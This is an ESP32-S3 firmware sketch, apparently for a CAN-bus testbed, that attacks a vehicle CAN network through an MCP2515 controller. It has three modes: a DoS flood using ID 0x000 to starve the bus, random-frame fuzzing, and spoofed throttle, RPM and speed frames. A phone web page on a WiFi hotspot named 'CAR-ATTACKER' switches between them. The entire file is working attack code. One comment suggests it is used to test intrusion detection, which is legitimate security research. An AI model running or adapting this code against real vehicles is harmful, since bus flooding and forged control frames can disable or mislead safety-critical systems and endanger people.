/*
  ESP32-S3 attacker - MCP2515 version (DoS, Fuzzy, Spoofing on the CAN bus)

  CAN interface: MCP2515 over SPI (replaces the ESP32's built-in TWAI, so no
  SN65HVD230 on this node). Wireless control: WiFi hotspot "CAR-ATTACKER" ->
  http://192.168.4.1  (buttons DoS / Fuzzy / Spoofing / STOP). Serial also works.

  Library: "mcp_can" by coryjfowler (already installed).

  ---- MCP2515 -> ESP32-S3 wiring ----
    VCC -> 5V (see level note)     GND -> GND
    CS  -> GPIO10                  SCK -> GPIO12
    SI  -> GPIO11 (MOSI)           SO  -> GPIO13 (MISO)
    INT -> GPIO14                  CANH/CANL -> bus
  Level note: at 5V the module's SO pin drives 5V into GPIO13 - add a level
  shifter on SO, or do the split-power mod (logic 3.3V, transceiver 5V).

  ---- Set your crystal! ----  Check the metal can on the module: 8 or 16 MHz.
*/

#include <SPI.h>
#include <mcp_can.h>
#include <WiFi.h>
#include <WebServer.h>

// MCP2515 crystal: MCP_8MHZ or MCP_16MHZ  <-- change if init fails
#define CRYSTAL  MCP_8MHZ

// SPI pins (ESP32-S3)
#define PIN_SCK  12
#define PIN_MISO 13
#define PIN_MOSI 11
#define PIN_CS   10
#define PIN_INT  14   // we poll, so this is optional; wire it anyway

MCP_CAN CAN(PIN_CS);

// ---- WiFi control (phone, no app, no internet) ----
const char *AP_SSID = "CAR-ATTACKER";
const char *AP_PASS = "attack1234";   // min 8 chars
WebServer server(80);

RTC_DATA_ATTR int bootCount = 0;

const unsigned long FUZZY_PERIOD_MS = 2;
const unsigned long SPOOF_PERIOD_MS = 8;
const uint32_t ID_THROTTLE = 0x100;

enum Mode { MODE_IDLE = 0, MODE_DOS = 1, MODE_FUZZY = 2, MODE_SPOOF = 3 };
Mode mode = MODE_IDLE;

unsigned long txCount = 0, txErrors = 0, rxCount = 0;
unsigned long lastFuzzy = 0, lastSpoof = 0, lastStatus = 0;
uint8_t spoofCounter = 0;
bool canOk = false;

static const char *MODE_NAMES[] = {"IDLE", "DoS", "Fuzzy", "Spoofing"};

void printHelp() { Serial.println("Commands: 0=stop  1=DoS  2=Fuzzy  3=Spoofing  h=help"); }

// ---- web page ----
String pageHtml() {
  String h = F("<!doctype html><html><head><meta charset='utf-8'>"
               "<meta name='viewport' content='width=device-width,initial-scale=1'>"
               "<meta http-equiv='refresh' content='2'><title>CAN Attacker</title><style>"
               "body{font-family:sans-serif;background:#0f1b33;color:#fff;text-align:center;padding:18px;margin:0}"
               "h2{margin:6px 0 2px}.cur{font-size:18px;margin:12px}"
               "a{display:block;margin:12px auto;max-width:340px;padding:20px;border-radius:14px;"
               "font-size:22px;font-weight:bold;text-decoration:none;color:#fff}"
               ".dos{background:#ef4444}.fz{background:#f59e0b}.sp{background:#3b82f6}.st{background:#10b981}</style>"
               "</head><body><h2>CAN Attacker</h2><div class='cur'>Mode : <b>");
  h += MODE_NAMES[mode];
  h += F("</b></div>"
         "<a class='dos' href='/set?m=1'>DoS (flood)</a>"
         "<a class='fz' href='/set?m=2'>Fuzzy</a>"
         "<a class='sp' href='/set?m=3'>Spoofing</a>"
         "<a class='st' href='/set?m=0'>STOP</a>"
         "</body></html>");
  return h;
}
void handleRoot() { server.send(200, "text/html", pageHtml()); }
void handleSet() {
  if (server.hasArg("m")) {
    int m = server.arg("m").toInt();
    if (m >= 0 && m <= 3) { mode = (Mode)m; Serial.printf("Web -> Mode: %s\n", MODE_NAMES[mode]); }
  }
  server.sendHeader("Location", "/");
  server.send(303);
}

bool sendFrame(uint32_t id, uint8_t *data, uint8_t len) {
  if (!canOk) return false;
  if (CAN.sendMsgBuf(id, 0, len, data) == CAN_OK) { txCount++; return true; }
  txErrors++; return false;
}

void doDoS() {
  uint8_t d[8] = {0};           // ID 0x000 wins arbitration -> starves the bus
  sendFrame(0x000, d, 8);
  yield();
}
void doFuzzy() {
  if (millis() - lastFuzzy < FUZZY_PERIOD_MS) return;
  lastFuzzy = millis();
  uint32_t id = random(0, 0x7FF + 1);
  uint8_t len = random(1, 9);
  uint8_t d[8];
  for (uint8_t i = 0; i < len; i++) d[i] = random(0, 256);
  sendFrame(id, d, len);
}
void doSpoof() {
  if (millis() - lastSpoof < SPOOF_PERIOD_MS) return;
  lastSpoof = millis();
  uint16_t fakeRpm = 6000;
  uint8_t d[8] = {0};
  d[0] = 100;                   // fake throttle 100%
  d[1] = fakeRpm >> 8;
  d[2] = fakeRpm & 0xFF;
  d[3] = 120;                   // fake speed
  d[7] = spoofCounter++;        // own counter -> breaks the ECU's sequence (IDS catches it)
  sendFrame(ID_THROTTLE, d, 8);
}

void drainReceive() {
  unsigned long id; uint8_t len; uint8_t buf[8];
  while (CAN.checkReceive() == CAN_MSGAVAIL) { CAN.readMsgBuf(&id, &len, buf); rxCount++; }
}

void handleSerial() {
  while (Serial.available()) {
    char c = Serial.read();
    switch (c) {
      case '0': mode = MODE_IDLE;  Serial.println("Mode: IDLE");     break;
      case '1': mode = MODE_DOS;   Serial.println("Mode: DoS");      break;
      case '2': mode = MODE_FUZZY; Serial.println("Mode: Fuzzy");    break;
      case '3': mode = MODE_SPOOF; Serial.println("Mode: Spoofing"); break;
      case 'h': printHelp(); break;
      default: break;
    }
  }
}

void setup() {
  Serial.begin(115200);
  delay(300);
  bootCount++;
  Serial.printf("\n\n========== BOOT #%d ==========\n\n", bootCount);

  // Custom SPI pins FIRST, so the library's internal SPI.begin() keeps them.
  SPI.begin(PIN_SCK, PIN_MISO, PIN_MOSI, PIN_CS);

  if (CAN.begin(MCP_ANY, CAN_500KBPS, CRYSTAL) == CAN_OK) {
    CAN.setMode(MCP_NORMAL);
    canOk = true;
    Serial.println("MCP2515 OK - 500 kbit/s, NORMAL mode");
  } else {
    Serial.println("MCP2515 init FAILED - check wiring and the crystal (8 or 16 MHz)");
  }

  WiFi.mode(WIFI_AP);
  WiFi.softAP(AP_SSID, AP_PASS);
  Serial.printf("WiFi hotspot: \"%s\"  pass: \"%s\"\n", AP_SSID, AP_PASS);
  Serial.print("Open on your phone: http://");
  Serial.println(WiFi.softAPIP());
  server.on("/", handleRoot);
  server.on("/set", handleSet);
  server.begin();

  printHelp();
}

void loop() {
  yield();
  server.handleClient();
  handleSerial();
  drainReceive();

  switch (mode) {
    case MODE_DOS:   doDoS();   break;
    case MODE_FUZZY: doFuzzy(); break;
    case MODE_SPOOF: doSpoof(); break;
    default: break;
  }

  if (millis() - lastStatus >= 500) {
    lastStatus = millis();
    Serial.print("mode=");    Serial.print(MODE_NAMES[mode]);
    Serial.print("  can=");   Serial.print(canOk ? "OK" : "DOWN");
    Serial.print("  tx=");    Serial.print(txCount);
    Serial.print("  txErr="); Serial.print(txErrors);
    Serial.print("  rx=");    Serial.println(rxCount);
  }
}
